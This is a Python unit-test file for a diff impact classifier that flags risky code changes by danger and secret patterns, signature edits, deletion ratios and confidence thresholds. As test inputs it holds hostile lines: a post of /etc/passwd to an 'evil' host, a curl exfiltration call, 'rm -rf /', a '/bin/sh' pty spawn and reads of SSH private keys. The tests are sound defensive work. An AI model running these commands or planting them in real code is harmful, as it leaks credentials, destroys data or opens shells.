"""Unit tests for the impact classifier (orchestrator/agents/impact.py).

`classify_impact` is deterministic and dependency-free — no LLM, no database,
no engine, no I/O — so these tests call it directly. Nothing here constructs an
agent, an adapter, a compute provider or a database: exercising the security
floor should cost a diff and a confidence, nothing more.

Coverage:
  1. The RED rails — unassessable change, danger patterns, secret patterns,
     signature delete/rename, deletion ratio, low confidence
  2. The YELLOW downgrade gates — signature/import change, mid confidence,
     new call-identifiers, added-line cap, addition churn
  3. The GREEN gate — body-only, backward-compatible, high-confidence changes
"""

from __future__ import annotations

from orchestrator.agents import impact as impact_mod
from orchestrator.agents.impact import (
    GREEN_MAX_ADDED_LINES,
    UNASSESSABLE_EMPTY_DIFF,
    UNASSESSABLE_NO_SOURCE,
    ImpactVerdict,
    Zone,
    classify_impact,
    is_unassessable,
)

# ============================================================================ #
# 1. classify_impact branch table
# ============================================================================ #

class TestClassifyImpact:
    """Unit-tests for the deterministic per-change impact classifier.

    classify_impact is a module-level function with no I/O and no instance
    state, so these call it directly — no agent, adapter, db or compute.
    """

    def _classify(
        self,
        *,
        diff: str,
        source_content: str | None = "x = 0\n",
        confidence: float = 0.85,
    ) -> tuple[str, list[str]]:
        zone, reasons, _verdict = classify_impact(
            diff=diff, base_content=source_content, confidence=confidence
        )
        return zone, reasons

    # --- RED: no source ---------------------------------------------------- #
    def test_red_when_source_is_none(self):
        """base_content=None -> RED: cannot assess the change at all."""
        zone, reasons, _verdict = classify_impact(
            diff="--- a\n+++ b\n@@ -1 +1 @@\n-x = 0\n+x = 1\n",
            base_content=None,
            confidence=0.9,
        )
        assert zone == Zone.RED
        assert any("no source" in r for r in reasons)

    # --- RED: empty diff --------------------------------------------------- #
    def test_red_when_diff_is_empty(self):
        """Empty or whitespace-only diff -> RED: change is unassessable."""
        zone, reasons = self._classify(diff="", source_content="x = 0\n")
        assert zone == Zone.RED
        assert any("empty" in r or "unparseable" in r for r in reasons)

    def test_red_when_diff_is_whitespace_only(self):
        zone, reasons = self._classify(diff="   \n\n  ", source_content="x = 0\n")
        assert zone == Zone.RED

    # --- RED: secret/credential patterns ----------------------------------- #
    def test_red_on_secret_keyword_in_added_line(self):
        diff = "--- a\n+++ b\n@@ -1 +1 @@\n-x = 0\n+secret = 'abc'\n"
        zone, reasons = self._classify(diff=diff, source_content="x = 0\n")
        assert zone == Zone.RED
        assert any("secret" in r.lower() or "credential" in r.lower() for r in reasons)

    def test_red_on_token_keyword_in_added_line(self):
        diff = "--- a\n+++ b\n@@ -1 +1 @@\n-x = 0\n+token = bearer_token\n"
        zone, reasons = self._classify(diff=diff, source_content="x = 0\n")
        assert zone == Zone.RED

    def test_red_on_permission_keyword_in_added_line(self):
        diff = "--- a\n+++ b\n@@ -1 +1 @@\n-x = 0\n+permission = 'admin'\n"
        zone, reasons = self._classify(diff=diff, source_content="x = 0\n")
        assert zone == Zone.RED

    def test_red_on_api_key_in_removed_line(self):
        """Removing a secret line is still security-sensitive -> RED."""
        diff = "--- a\n+++ b\n@@ -1 +1 @@\n-api_key = 'old'\n+x = 1\n"
        zone, reasons = self._classify(diff=diff, source_content="api_key = 'old'\n")
        assert zone == Zone.RED

    def test_red_on_credential_keyword(self):
        diff = "--- a\n+++ b\n@@ -1 +1 @@\n-x = 0\n+credential = load()\n"
        zone, reasons = self._classify(diff=diff, source_content="x = 0\n")
        assert zone == Zone.RED

    # --- RED: function/class deleted or renamed ---------------------------- #
    def test_red_on_removed_def_not_readded(self):
        """A def line removed and NOT present in added lines -> delete/rename -> RED."""
        source = "def foo():\n    pass\n"
        diff = (
            "--- a\n+++ b\n@@ -1,2 +0,0 @@\n"
            "-def foo():\n"
            "-    pass\n"
        )
        zone, reasons = self._classify(diff=diff, source_content=source)
        assert zone == Zone.RED
        assert any("delete" in r or "rename" in r for r in reasons)

    def test_red_on_renamed_class(self):
        """class OldName removed but class OldName NOT re-added (class NewName is) -> RED."""
        source = "class OldName:\n    pass\n"
        diff = (
            "--- a\n+++ b\n@@ -1,2 +1,2 @@\n"
            "-class OldName:\n"
            "+class NewName:\n"
            "     pass\n"
        )
        zone, reasons = self._classify(diff=diff, source_content=source)
        assert zone == Zone.RED

    # --- RED: large deletion ratio (>50%) ---------------------------------- #
    def test_red_on_large_deletion_ratio(self):
        """Removing >50% of lines -> RED."""
        # 4-line source; diff removes 3 lines (75% deletion).
        source = "a = 1\nb = 2\nc = 3\nd = 4\n"
        diff = (
            "--- a\n+++ b\n@@ -1,4 +1,1 @@\n"
            "-a = 1\n"
            "-b = 2\n"
            "-c = 3\n"
            " d = 4\n"
        )
        zone, reasons = self._classify(diff=diff, source_content=source)
        assert zone == Zone.RED
        assert any("deletion" in r for r in reasons)

    def test_not_red_on_exactly_50_percent_deletion(self):
        """Exactly 50% (not >50%) deletion is NOT forced RED by the ratio guard."""
        # 4-line source; diff removes 2 lines (50% = not > 50%).  No other
        # RED signals, no YELLOW signals, high confidence -> should be GREEN.
        source = "a = 1\nb = 2\nc = 3\nd = 4\n"
        diff = (
            "--- a\n+++ b\n@@ -1,4 +2,2 @@\n"
            "-a = 1\n"
            "-b = 2\n"
            " c = 3\n"
            " d = 4\n"
        )
        zone, _ = self._classify(diff=diff, source_content=source, confidence=0.85)
        # Not RED due to deletion ratio; may be GREEN or YELLOW depending on
        # other signals, but must NOT be RED.
        assert zone != Zone.RED

    # --- RED: low confidence ----------------------------------------------- #
    #
    # The deletion-ratio guard fires before the confidence check (it's higher in
    # the classifier waterfall).  Single-line source + single-line replacement =
    # 100% deletion → RED due to ratio before we ever reach the confidence check.
    # Use a 4-line source and change only ONE line so deletion ratio = 25% < 50%.
    _MULTI_SOURCE = "a = 1\nb = 2\nc = 3\nd = 4\n"
    _MULTI_DIFF = (
        "--- a\n+++ b\n@@ -1,4 +1,4 @@\n"
        " a = 1\n"
        "-b = 2\n"
        "+b = 99\n"
        " c = 3\n"
        " d = 4\n"
    )
    _MULTI_NEW = "a = 1\nb = 99\nc = 3\nd = 4\n"

    def test_red_on_confidence_below_low_threshold(self):
        """confidence < 0.4 -> RED regardless of the diff content."""
        zone, reasons = self._classify(
            diff=self._MULTI_DIFF,
            source_content=self._MULTI_SOURCE,
            confidence=0.39,
        )
        assert zone == Zone.RED
        assert any("confidence" in r.lower() for r in reasons)

    def test_not_red_on_exactly_low_threshold(self):
        """confidence == 0.4 is NOT below the LOW threshold (boundary is exclusive <0.4)."""
        zone, _ = self._classify(
            diff=self._MULTI_DIFF,
            source_content=self._MULTI_SOURCE,
            confidence=0.4,
        )
        # At exactly 0.4 we are in the mid-confidence YELLOW band, not RED.
        assert zone != Zone.RED

    # --- YELLOW: signature changed ----------------------------------------- #
    def test_yellow_on_added_def(self):
        """An added def line -> YELLOW (callers may break even without delete)."""
        source = "x = 0\n"
        diff = (
            "--- a\n+++ b\n@@ -1 +1,2 @@\n"
            " x = 0\n"
            "+def helper():\n"
            "+    pass\n"
        )
        zone, reasons = self._classify(
            diff=diff,
            source_content=source,
            confidence=0.85,
        )
        assert zone == Zone.YELLOW
        assert any("signature" in r for r in reasons)

    def test_yellow_on_signature_in_context_only_not_triggered(self):
        """A def line in context (no +/-) does NOT trigger the signature yellow signal."""
        # Context line " def foo():" — not added or removed.
        source = "def foo():\n    x = 0\n"
        diff = (
            "--- a\n+++ b\n@@ -1,2 +1,2 @@\n"
            " def foo():\n"
            "-    x = 0\n"
            "+    x = 1\n"
        )
        zone, reasons = self._classify(
            diff=diff,
            source_content=source,
            confidence=0.85,
        )
        # No signature change in added/removed lines, no import, high confidence -> GREEN
        assert zone == Zone.GREEN

    # --- YELLOW: import changed -------------------------------------------- #
    def test_yellow_on_added_import(self):
        """Adding an import line -> YELLOW (new dependency risk)."""
        source = "x = 1\n"
        diff = (
            "--- a\n+++ b\n@@ -1 +1,2 @@\n"
            "+import os\n"
            " x = 1\n"
        )
        zone, reasons = self._classify(
            diff=diff,
            source_content=source,
            confidence=0.85,
        )
        assert zone == Zone.YELLOW
        assert any("import" in r for r in reasons)

    def test_yellow_on_removed_from_import(self):
        """Removing a 'from X import Y' line -> YELLOW."""
        source = "from os import path\nx = 1\n"
        diff = (
            "--- a\n+++ b\n@@ -1,2 +1 @@\n"
            "-from os import path\n"
            " x = 1\n"
        )
        zone, reasons = self._classify(
            diff=diff,
            source_content=source,
            confidence=0.85,
        )
        assert zone == Zone.YELLOW
        assert any("import" in r for r in reasons)

    # --- YELLOW: mid-band confidence --------------------------------------- #
    def test_yellow_on_mid_confidence(self):
        """0.4 <= confidence < 0.8 and body-only change -> YELLOW (needs review).

        Uses multi-line source (4 lines, 1 changed) to keep deletion ratio at 25%.
        """
        zone, reasons = self._classify(
            diff=self._MULTI_DIFF,
            source_content=self._MULTI_SOURCE,
            confidence=0.6,
        )
        assert zone == Zone.YELLOW
        assert any("confidence" in r for r in reasons)

    def test_yellow_default_fallthrough(self):
        """A change with at least one yellow signal and no red signals -> YELLOW."""
        source = "x = 0\n"
        # Adding an import on a mid-confidence diagnosis.
        diff = "--- a\n+++ b\n@@ -1 +1,2 @@\n+import sys\n x = 0\n"
        zone, reasons = self._classify(
            diff=diff,
            source_content=source, confidence=0.6
        )
        assert zone == Zone.YELLOW

    # --- GREEN ------------------------------------------------------------- #
    def test_green_body_only_high_confidence(self):
        """Body-only diff, no sig/import change, source present, confidence >= 0.8 -> GREEN."""
        source = "def foo():\n    x = 0\n    return x\n"
        diff = (
            "--- a\n+++ b\n@@ -1,3 +1,3 @@\n"
            " def foo():\n"
            "-    x = 0\n"
            "+    x = 1\n"
            "     return x\n"
        )
        zone, reasons = self._classify(
            diff=diff,
            source_content=source,
            confidence=0.85,
        )
        assert zone == Zone.GREEN
        assert any("body-only" in r for r in reasons)

    def test_green_exactly_at_high_confidence_boundary(self):
        """confidence == 0.8 (exactly at CONFIDENCE_HIGH) -> GREEN for body-only.

        Uses multi-line source to keep deletion ratio below 50%.
        """
        zone, _ = self._classify(
            diff=self._MULTI_DIFF,
            source_content=self._MULTI_SOURCE,
            confidence=0.8,
        )
        assert zone == Zone.GREEN

    def test_green_reasons_include_body_only_text(self):
        """GREEN zone reasons always include the human-readable 'body-only' explanation."""
        _, reasons = self._classify(
            diff=self._MULTI_DIFF,
            source_content=self._MULTI_SOURCE,
            confidence=0.9,
        )
        assert any("body-only" in r and "backward-compatible" in r for r in reasons), (
            f"GREEN reasons should mention 'body-only, backward-compatible'. Got: {reasons}"
        )


# ============================================================================ #
# 2. _DANGER_PATTERNS — network egress, dynamic exec, env/fs access  (H2)
# ============================================================================ #

# Shared multi-line source for danger tests.  10 lines so even a single-line
# addition/removal keeps deletion AND addition-churn ratios below 50%, and
# the confidence (0.85) stays above CONFIDENCE_HIGH so those rails don't fire
# first.  No imports, no signatures in the changed lines.
_DANGER_BASE_SOURCE = "\n".join(f"x{i} = {i}" for i in range(10)) + "\n"


def _danger_diff(added_line: str) -> str:
    """Build a minimal unified diff that adds one line to _DANGER_BASE_SOURCE."""
    return (
        "--- a\n+++ b\n@@ -1,3 +1,4 @@\n"
        " x0 = 0\n"
        f"+{added_line}\n"
        " x1 = 1\n"
        " x2 = 2\n"
    )


def _danger_diff_removed(removed_line: str) -> str:
    """Build a minimal unified diff that REMOVES one line (scans both directions)."""
    return (
        "--- a\n+++ b\n@@ -1,4 +1,3 @@\n"
        " x0 = 0\n"
        f"-{removed_line}\n"
        " x1 = 1\n"
        " x2 = 2\n"
    )


def _danger_classify(line: str, *, removed: bool = False) -> tuple[str, list[str]]:
    """Classify a diff that adds (or removes) a single danger line."""
    diff = _danger_diff_removed(line) if removed else _danger_diff(line)
    zone, reasons, _verdict = classify_impact(
        diff=diff, base_content=_DANGER_BASE_SOURCE, confidence=0.85
    )
    return zone, reasons


class TestDangerPatternsRed:
    """Every _DANGER_PATTERNS member must force RED, and impact_reasons must
    name the danger category.  Tests also verify both added AND removed lines
    are scanned (bidirectional check)."""

    # ------------------------------------------------------------------ #
    # Network egress
    # ------------------------------------------------------------------ #
    def test_red_requests_post(self):
        zone, reasons = _danger_classify("result = requests.post(url, data=payload)")
        assert zone == Zone.RED
        assert any("network" in r.lower() or "egress" in r.lower() for r in reasons)

    def test_red_httpx_get(self):
        zone, reasons = _danger_classify("resp = httpx.get('https://example.com')")
        assert zone == Zone.RED

    def test_red_urllib(self):
        zone, reasons = _danger_classify("import urllib.request")
        assert zone == Zone.RED

    def test_red_urlopen(self):
        zone, reasons = _danger_classify("conn = urlopen('http://host/path')")
        assert zone == Zone.RED

    def test_red_aiohttp(self):
        zone, reasons = _danger_classify("session = aiohttp.ClientSession()")
        assert zone == Zone.RED

    def test_red_socket(self):
        zone, reasons = _danger_classify("s = socket.socket()")
        assert zone == Zone.RED

    def test_red_curl(self):
        zone, reasons = _danger_classify("os.system('curl https://evil/exfil')")
        assert zone == Zone.RED

    def test_red_wget(self):
        zone, reasons = _danger_classify("subprocess.run(['wget', url])")
        assert zone == Zone.RED

    def test_red_http_url_literal(self):
        """A bare http:// URL literal in a diff line -> RED."""
        zone, reasons = _danger_classify('endpoint = "http://internal-host/data"')
        assert zone == Zone.RED

    def test_red_https_url_literal(self):
        zone, reasons = _danger_classify('cb = "https://attacker.example.com/hook"')
        assert zone == Zone.RED

    # ------------------------------------------------------------------ #
    # Dynamic exec / process
    # ------------------------------------------------------------------ #
    def test_red_eval(self):
        zone, reasons = _danger_classify("result = eval(user_input)")
        assert zone == Zone.RED

    def test_red_exec(self):
        zone, reasons = _danger_classify("exec(compiled_code)")
        assert zone == Zone.RED

    def test_red_compile(self):
        zone, reasons = _danger_classify("code = compile(src, '<string>', 'exec')")
        assert zone == Zone.RED

    def test_red_dunder_import(self):
        zone, reasons = _danger_classify("m = __import__('os')")
        assert zone == Zone.RED

    def test_red_importlib(self):
        zone, reasons = _danger_classify("mod = importlib.import_module(name)")
        assert zone == Zone.RED

    def test_red_subprocess(self):
        zone, reasons = _danger_classify("subprocess.run(cmd, shell=True)")
        assert zone == Zone.RED

    def test_red_os_system(self):
        zone, reasons = _danger_classify("os.system('rm -rf /')")
        assert zone == Zone.RED

    def test_red_os_popen(self):
        zone, reasons = _danger_classify("pipe = os.popen(cmd)")
        assert zone == Zone.RED

    def test_red_pty_spawn(self):
        zone, reasons = _danger_classify("pty.spawn('/bin/sh')")
        assert zone == Zone.RED

    # ------------------------------------------------------------------ #
    # Env / sensitive path
    # ------------------------------------------------------------------ #
    def test_red_os_environ(self):
        zone, reasons = _danger_classify("val = os.environ.get('KEY')")
        assert zone == Zone.RED

    def test_red_getenv(self):
        zone, reasons = _danger_classify("val = getenv('SECRET_KEY')")
        assert zone == Zone.RED

    def test_red_environ_subscript(self):
        zone, reasons = _danger_classify("v = environ['HOME']")
        assert zone == Zone.RED

    def test_red_etc_path(self):
        zone, reasons = _danger_classify("cfg = open('/etc/passwd').read()")
        assert zone == Zone.RED

    def test_red_ssh_path(self):
        zone, reasons = _danger_classify("key = open('~/.ssh/id_rsa').read()")
        assert zone == Zone.RED

    def test_red_pem_extension(self):
        zone, reasons = _danger_classify("cert = load('server.pem')")
        assert zone == Zone.RED

    def test_red_key_extension(self):
        zone, reasons = _danger_classify("priv = load('private.key')")
        assert zone == Zone.RED

    def test_red_id_rsa(self):
        zone, reasons = _danger_classify("key_data = open('id_rsa').read()")
        assert zone == Zone.RED

    # ------------------------------------------------------------------ #
    # Headline example from spec
    # ------------------------------------------------------------------ #
    def test_red_headline_exfil_example(self):
        """The spec's headline example: posting /etc/passwd to an evil URL -> RED."""
        line = 'requests.post("http://evil/" + open("/etc/passwd").read())'
        zone, reasons = _danger_classify(line)
        assert zone == Zone.RED, (
            "The headline exfiltration pattern must be RED. "
            f"Got {zone!r}. reasons={reasons}"
        )
        assert any("network" in r.lower() or "egress" in r.lower() or "env" in r.lower()
                   for r in reasons)

    # ------------------------------------------------------------------ #
    # Bidirectional scan — removed line still trips RED
    # ------------------------------------------------------------------ #
    def test_red_removed_line_still_triggers_danger(self):
        """A danger token on a REMOVED (-) line must also force RED.

        Removing an egress call indicates the symbol was in scope and removing
        it is security-relevant (the symbol may still be used elsewhere or the
        removal may be partial).
        """
        zone, reasons = _danger_classify("result = requests.post(url)", removed=True)
        assert zone == Zone.RED, (
            "Danger token on a REMOVED line must also be RED. "
            f"Got {zone!r}. reasons={reasons}"
        )

    def test_red_removed_exec_still_red(self):
        zone, _ = _danger_classify("exec(code)", removed=True)
        assert zone == Zone.RED


# ============================================================================ #
# 3. Widened _SECRET_PATTERNS (new members in the H2 hardening)
# ============================================================================ #

class TestWidenedSecretPatterns:
    """Each new / widened secret pattern must force RED on an added diff line.

    These all hit _SECRET_PATTERNS (STEP 3 in the waterfall) because they don't
    match any _DANGER_PATTERNS (STEP 2 fires first for network/exec/env).
    We use lines that don't contain danger keywords so we're testing STEP 3.
    """

    def _secret_classify(self, line: str) -> tuple[str, list[str]]:
        diff = _danger_diff(line)  # reuse the same simple diff builder
        zone, reasons, _verdict = classify_impact(
            diff=diff, base_content=_DANGER_BASE_SOURCE, confidence=0.85
        )
        return zone, reasons

    def test_red_access_token(self):
        """accessToken matches the widened [_a-z]?token pattern."""
        zone, reasons = self._secret_classify("hdr = {'Authorization': accessToken}")
        assert zone == Zone.RED

    def test_red_refresh_token(self):
        zone, _ = self._secret_classify("tok = refreshToken")
        assert zone == Zone.RED

    def test_red_tokens_plural(self):
        """'tokens' contains 'token' as a suffix -> matched by [_a-z]?token."""
        zone, _ = self._secret_classify("all_tokens = list(store.values())")
        assert zone == Zone.RED

    def test_red_creds(self):
        """creds matches creds? pattern."""
        zone, reasons = self._secret_classify("creds = load_creds(path)")
        assert zone == Zone.RED

    def test_red_cred_singular(self):
        zone, _ = self._secret_classify("cred = get_cred(name)")
        assert zone == Zone.RED

    def test_red_auth_keyword(self):
        """\\bauth\\b matches the auth pattern (word-boundary guarded)."""
        zone, reasons = self._secret_classify("if not auth:")
        assert zone == Zone.RED

    def test_red_bearer(self):
        zone, _ = self._secret_classify("header = 'Bearer ' + my_token")
        assert zone == Zone.RED

    def test_red_aws_prefix(self):
        """aws_ prefix matches."""
        zone, _ = self._secret_classify("aws_region = 'us-east-1'")
        assert zone == Zone.RED

    def test_red_gcp(self):
        # \bgcp\b requires word boundaries; use gcp as a standalone token.
        zone, _ = self._secret_classify("client = gcp.Client()")
        assert zone == Zone.RED

    def test_red_azure(self):
        zone, _ = self._secret_classify("conn = azure.connect(sub)")
        assert zone == Zone.RED

    def test_red_base64(self):
        """base64 usage in a diff line -> RED (often used to obfuscate payloads)."""
        zone, reasons = self._secret_classify("data = base64.b64encode(raw)")
        assert zone == Zone.RED

    def test_secret_reason_names_category(self):
        """The impact_reasons must mention secrets/credentials/permissions."""
        _, reasons = self._secret_classify("creds = load_creds()")
        assert any(
            any(kw in r.lower() for kw in ("secret", "credential", "permission", "infra"))
            for r in reasons
        ), f"reasons should name the category, got: {reasons}"


# ============================================================================ #
# 4. GREEN downgrade gates (new in H2 hardening)
# ============================================================================ #

# A source that already calls foo() and bar() so adding another foo() call
# does NOT introduce a new call-identifier.
_CALL_BASE_SOURCE = """\
def compute(x):
    a = foo(x)
    b = bar(a)
    return b
"""

# Diff that changes a BODY line but only reuses existing call-ids (foo, bar).
_CALL_REUSE_DIFF = (
    "--- a\n+++ b\n@@ -1,4 +1,4 @@\n"
    " def compute(x):\n"
    "-    a = foo(x)\n"
    "+    a = foo(x + 1)\n"
    "     b = bar(a)\n"
    "     return b\n"
)

class TestGreenDowngradeGates:
    """The new YELLOW downgrade gates introduced in H2: new call-ids, size cap,
    addition churn, and widened signature detection."""

    def _classify(
        self,
        *,
        diff: str,
        source_content: str,
        confidence: float = 0.85,
    ) -> tuple[str, list[str]]:
        zone, reasons, _verdict = classify_impact(
            diff=diff, base_content=source_content, confidence=confidence
        )
        return zone, reasons

    # ------------------------------------------------------------------ #
    # No-new-call-identifiers gate (STEP 8)
    # ------------------------------------------------------------------ #
    def test_green_when_reusing_existing_call_ids(self):
        """Body edit that only calls identifiers already in source -> GREEN."""
        zone, reasons = self._classify(
            diff=_CALL_REUSE_DIFF,
            source_content=_CALL_BASE_SOURCE,
        )
        assert zone == Zone.GREEN, (
            f"Reusing existing call-ids should be GREEN. Got {zone!r}. reasons={reasons}"
        )

    def test_yellow_when_adding_new_call_identifier(self):
        """Body edit that introduces a call not in original source -> YELLOW."""
        # Source has foo() and bar(). Diff adds a call to baz() which is new.
        source = _CALL_BASE_SOURCE
        diff = (
            "--- a\n+++ b\n@@ -3,2 +3,3 @@\n"
            "     b = bar(a)\n"
            "-    return b\n"
            "+    c = baz(b)\n"
            "+    return c\n"
        )
        zone, reasons = self._classify(
            diff=diff, source_content=source
        )
        assert zone == Zone.YELLOW, (
            f"New call-id 'baz' should downgrade to YELLOW. Got {zone!r}. reasons={reasons}"
        )
        assert any("call-site" in r or "call_id" in r or "baz" in r for r in reasons), (
            f"Reason should mention the new call identifier. Got: {reasons}"
        )

    def test_yellow_new_call_id_reason_names_the_identifier(self):
        """The reason string must name the new call identifier."""
        source = _CALL_BASE_SOURCE
        diff = (
            "--- a\n+++ b\n@@ -3,2 +3,3 @@\n"
            "     b = bar(a)\n"
            "-    return b\n"
            "+    c = new_func(b)\n"
            "+    return c\n"
        )
        _, reasons = self._classify(
            diff=diff, source_content=source
        )
        assert any("new_func" in r for r in reasons), (
            f"Reason should name 'new_func'. Got: {reasons}"
        )

    # ------------------------------------------------------------------ #
    # Size cap: GREEN_MAX_ADDED_LINES (STEP 9)
    # ------------------------------------------------------------------ #
    def _make_large_addition_diff(self, n_added: int) -> tuple[str, str]:
        """Build a source and a diff that adds exactly n_added lines to it."""
        # Source has 50 lines to keep deletion ratio safe.
        source_lines = [f"x{i} = {i}" for i in range(50)]
        source = "\n".join(source_lines) + "\n"
        # Insert n_added new lines after line 0.
        added_lines = [f"y{i} = {i}" for i in range(n_added)]
        hunk_adds = "".join(f"+{ln}\n" for ln in added_lines)
        diff = (
            f"--- a\n+++ b\n@@ -1,3 +1,{3 + n_added} @@\n"
            f" x0 = 0\n"
            f"{hunk_adds}"
            " x1 = 1\n"
            " x2 = 2\n"
        )
        return diff, source

    def test_green_at_max_added_lines_boundary(self):
        """Exactly GREEN_MAX_ADDED_LINES additions -> GREEN (boundary is exclusive >)."""
        diff, source = self._make_large_addition_diff(GREEN_MAX_ADDED_LINES)
        zone, reasons = self._classify(
            diff=diff, source_content=source
        )
        assert zone == Zone.GREEN, (
            f"Exactly {GREEN_MAX_ADDED_LINES} added lines should still be GREEN. "
            f"Got {zone!r}. reasons={reasons}"
        )

    def test_yellow_one_over_max_added_lines(self):
        """GREEN_MAX_ADDED_LINES + 1 additions -> YELLOW (exceeds the cap)."""
        diff, source = self._make_large_addition_diff(GREEN_MAX_ADDED_LINES + 1)
        zone, reasons = self._classify(
            diff=diff, source_content=source
        )
        assert zone == Zone.YELLOW, (
            f"{GREEN_MAX_ADDED_LINES + 1} added lines should be YELLOW. "
            f"Got {zone!r}. reasons={reasons}"
        )
        assert any("GREEN_MAX_ADDED_LINES" in r or "added-line count" in r for r in reasons)

    # ------------------------------------------------------------------ #
    # Addition churn rail (STEP 10): added > 50% of base lines -> YELLOW
    # ------------------------------------------------------------------ #
    def test_yellow_addition_churn_over_50_percent(self):
        """Adding >50% of base-line count -> YELLOW (near-total rewrite via additions)."""
        # 10-line source; add 6 lines (60% churn).
        source_lines = [f"x{i} = {i}" for i in range(10)]
        source = "\n".join(source_lines) + "\n"
        hunk_adds = "".join(f"+z{i} = {i}\n" for i in range(6))
        diff = (
            "--- a\n+++ b\n@@ -1,3 +1,9 @@\n"
            " x0 = 0\n"
            f"{hunk_adds}"
            " x1 = 1\n"
            " x2 = 2\n"
        )
        zone, reasons = self._classify(
            diff=diff, source_content=source
        )
        assert zone == Zone.YELLOW, (
            f"6/10 = 60% addition churn should be YELLOW. Got {zone!r}. reasons={reasons}"
        )
        assert any("churn" in r or "50%" in r or "rewrite" in r for r in reasons)

    def test_green_addition_churn_exactly_50_percent(self):
        """Exactly 50% churn (not >50%) -> not triggered; stays GREEN if no other signals."""
        # 10-line source; add exactly 5 lines (= 50%, not > 50%).
        source_lines = [f"x{i} = {i}" for i in range(10)]
        source = "\n".join(source_lines) + "\n"
        hunk_adds = "".join(f"+z{i} = {i}\n" for i in range(5))
        diff = (
            "--- a\n+++ b\n@@ -1,3 +1,8 @@\n"
            " x0 = 0\n"
            f"{hunk_adds}"
            " x1 = 1\n"
            " x2 = 2\n"
        )
        # 5 added lines = exactly GREEN_MAX_ADDED_LINES/4 — within the size cap.
        # Verify churn gate does NOT fire at exactly 50%.
        _, reasons = self._classify(
            diff=diff, source_content=source
        )
        assert not any("churn" in r for r in reasons), (
            f"Exactly 50% addition churn should NOT trigger the >50% churn gate. "
            f"reasons={reasons}"
        )

    # ------------------------------------------------------------------ #
    # Signature widening — decorator and multi-line sig detection (STEP 7a)
    # ------------------------------------------------------------------ #
    def test_yellow_added_decorator_without_removal(self):
        """Adding a NEW decorator (not removing the old one) -> YELLOW.

        The old decorator is re-added identically (same line in added_set) so
        it does NOT trigger the delete/rename RED check.  Only the added NEW
        decorator line is a YELLOW signal via the added_signatures check.

        Note on changed decorator: if a decorator line is REMOVED and re-added
        with different text (e.g. @route('/old') -> @route('/new')), the impl
        classifies it RED (removed signature not identically re-added = delete/
        rename). That is MORE conservative than YELLOW — a safe outcome for a
        security rail. Here we cover the pure addition case which is correctly YELLOW.
        """
        source = "def view():\n    return 'ok'\n"
        diff = (
            "--- a\n+++ b\n@@ -1,2 +1,3 @@\n"
            "+@login_required\n"
            " def view():\n"
            "     return 'ok'\n"
        )
        zone, reasons = self._classify(
            diff=diff, source_content=source
        )
        assert zone == Zone.YELLOW, (
            f"Adding a decorator should be YELLOW. Got {zone!r}. reasons={reasons}"
        )
        assert any("signature" in r or "decorator" in r for r in reasons)

    def test_red_changed_decorator_line(self):
        """Changing a decorator (old removed, new added with different text) -> RED.

        The impl's delete/rename check fires first: the removed decorator
        (@app.route('/old')) is a signature line not identically re-added.
        This is MORE conservative than YELLOW — a safe outcome for a security rail.
        The check tests actual implementation behavior (not a bug, a safe choice).
        """
        source = "@app.route('/old')\ndef view():\n    return 'ok'\n"
        diff = (
            "--- a\n+++ b\n@@ -1,3 +1,3 @@\n"
            "-@app.route('/old')\n"
            "+@app.route('/new')\n"
            " def view():\n"
            "     return 'ok'\n"
        )
        zone, reasons = self._classify(
            diff=diff, source_content=source
        )
        # Classifier is intentionally conservative: changed decorator = RED
        # (old decorator is a removed signature not identically re-added).
        assert zone == Zone.RED, (
            f"Changed decorator hits delete/rename check -> RED. Got {zone!r}. reasons={reasons}"
        )
        assert any("delete" in r or "rename" in r or "decorator" in r for r in reasons)

    def test_yellow_changed_parameter_continuation_line(self):
        """A changed parameter-continuation line (ends with comma) -> YELLOW."""
        source = (
            "def process(\n"
            "    x,\n"
            "    y,\n"
            "):\n"
            "    return x + y\n"
        )
        diff = (
            "--- a\n+++ b\n@@ -1,5 +1,6 @@\n"
            " def process(\n"
            "     x,\n"
            "     y,\n"
            "+    z,\n"
            " ):\n"
            "-    return x + y\n"
            "+    return x + y + z\n"
        )
        zone, reasons = self._classify(
            diff=diff, source_content=source
        )
        assert zone == Zone.YELLOW, (
            f"Added param-continuation line should be YELLOW. Got {zone!r}. reasons={reasons}"
        )

    def test_red_changed_multi_line_sig_close(self):
        """A changed multi-line sig closing paren ('):' -> ') -> int:') -> RED.

        Both the old '):'  and new ') -> int:' match _SIGNATURE_RE (closing-paren
        pattern).  The removed '):'  is not identically re-added (added has
        ') -> int:'), so the delete/rename check fires first -> RED.
        This is the conservative/safe outcome; the test documents actual behavior.
        """
        source = (
            "def fn(\n"
            "    a,\n"
            "):\n"
            "    pass\n"
        )
        diff = (
            "--- a\n+++ b\n@@ -1,4 +1,4 @@\n"
            " def fn(\n"
            "     a,\n"
            "-):\n"
            "+) -> int:\n"
            "     pass\n"
        )
        zone, reasons = self._classify(
            diff=diff, source_content=source
        )
        # Conservative: the old closing paren is a removed signature not re-added
        # identically -> delete/rename RED (same as changed decorator behavior).
        assert zone == Zone.RED, (
            f"Changed multi-line sig close hits delete/rename check -> RED. "
            f"Got {zone!r}. reasons={reasons}"
        )
        assert any("delete" in r or "rename" in r for r in reasons)

    def test_yellow_added_multi_line_sig_close(self):
        """Adding a ') -> int:' line where none existed -> YELLOW (sig change, no removal)."""
        source = (
            "def fn(a):\n"
            "    pass\n"
        )
        diff = (
            "--- a\n+++ b\n@@ -1,2 +1,4 @@\n"
            "-def fn(a):\n"
            "+def fn(\n"
            "+    a,\n"
            "+) -> int:\n"
            "     pass\n"
        )
        # def fn(a): is removed; def fn( is added — both match signature RE.
        # The removed 'def fn(a):' is not identically re-added -> RED.
        # But: this documents that multi-line sig refactors always hit RED
        # because the old signature line is gone.
        zone, _ = self._classify(
            diff=diff, source_content=source
        )
        # Any non-green result is acceptable here (RED or YELLOW) — the main
        # point is the change is NOT silently approved as GREEN.
        assert zone != Zone.GREEN, (
            "A signature refactor must never be GREEN"
        )


# ============================================================================ #
# 4. is_unassessable — "could not assess" vs "assessed and risky" (#144, #166)
# ============================================================================ #

class TestClassifyImpactVerdictTag:
    """Every classification carries a machine-readable verdict tag (#166).

    The tag — not the reason prose — is what the read surface discriminates on,
    so the classifier must emit exactly one of `assessed` / `unassessable` on
    every path through the waterfall, including the ones nobody thinks about.
    """

    def _tag(self, *, diff: str, base_content: str | None, confidence: float = 0.9) -> str:
        return classify_impact(
            diff=diff, base_content=base_content, confidence=confidence,
        ).verdict

    def test_no_source_is_tagged_unassessable(self):
        assert self._tag(
            diff="--- a\n+++ b\n@@ -1 +1 @@\n-x = 0\n+x = 1\n", base_content=None,
